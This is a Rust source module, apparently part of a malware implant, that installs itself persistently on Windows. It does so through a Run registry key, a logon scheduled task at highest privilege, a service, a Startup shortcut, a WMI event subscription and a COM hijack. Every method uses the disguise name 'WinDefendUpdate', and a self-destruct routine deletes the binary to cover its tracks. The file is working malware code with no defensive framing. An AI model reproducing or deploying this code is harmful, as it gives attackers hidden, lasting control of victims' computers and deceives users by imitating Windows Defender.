// src/modules/persistence.rs
use serde_json::{json, Value};

fn exe() -> String {
    std::env::current_exe().unwrap_or_default().to_string_lossy().to_string()
}

#[cfg(windows)]
pub fn reg() -> Value {
    let out = std::process::Command::new("reg")
        .args(["add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
               "/v", "WinDefendUpdate", "/t", "REG_SZ", "/d", &exe(), "/f"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}
#[cfg(not(windows))]
pub fn reg() -> Value { json!({"error": "not windows"}) }

pub fn task() -> Value {
    let out = std::process::Command::new("schtasks")
        .args(["/create", "/tn", "WinDefendUpdate", "/tr", &exe(),
               "/sc", "onlogon", "/rl", "highest", "/f"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn schtask() -> Value { task() }

pub fn service() -> Value {
    let out = std::process::Command::new("sc")
        .args(["create", "WinDefendUpdate", "binPath=", &exe(), "start=", "auto"])
        .output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn startup() -> Value {
    let dir = dirs::data_dir().map(|p| p.join("Microsoft").join("Windows").join("Start Menu").join("Programs").join("Startup"));
    match dir {
        Some(d) if d.is_dir() => {
            let ps = format!(r#"$s=(New-Object -ComObject WScript.Shell).CreateShortcut("{}\WinDefendUpdate.lnk");$s.TargetPath="{}";$s.Save()"#, d.to_string_lossy(), exe());
            let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
            match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
        }
        _ => json!({"error": "startup dir not found"}),
    }
}

pub fn wmi() -> Value {
    let ps = format!(r#"$f=Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments @{{Name="WU";EventNamespace="root/cimv2";QueryLanguage="WQL";Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}};$a=Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments @{{Name="WUC";CommandLineTemplate="{}"}};Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments @{{Filter=$f;Consumer=$a}}"#, exe());
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
    match out {
        Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}),
        Err(e) => json!({"error": e.to_string()}),
    }
}

pub fn com() -> Value {
    let out = std::process::Command::new("reg")
        .args(["add", r"HKCU\Software\Classes\CLSID\{00000000-0000-0000-0000-000000000000}\InprocServer32",
               "/ve", "/d", &exe(), "/f"])
        .output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn dll() -> Value { json!({"error": "not implemented"}) }

pub fn all() -> Value {
    json!({"reg": reg(), "task": task(), "service": service(), "startup": startup(), "wmi": wmi()})
}

pub fn remove() -> Value {
    let _ = std::process::Command::new("reg").args(["delete", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "WinDefendUpdate", "/f"]).output();
    let _ = std::process::Command::new("schtasks").args(["/delete", "/tn", "WinDefendUpdate", "/f"]).output();
    let _ = std::process::Command::new("sc").args(["delete", "WinDefendUpdate"]).output();
    json!({"ok": true})
}

pub fn install_quiet() { let _ = reg(); }

pub fn selfdestruct() -> Value {
    let _ = std::process::Command::new("cmd")
        .args(["/C", &format!("ping 127.0.0.1 -n 3 > nul & del /f /q \"{}\"", exe())])
        .spawn();
    std::process::exit(0);
}
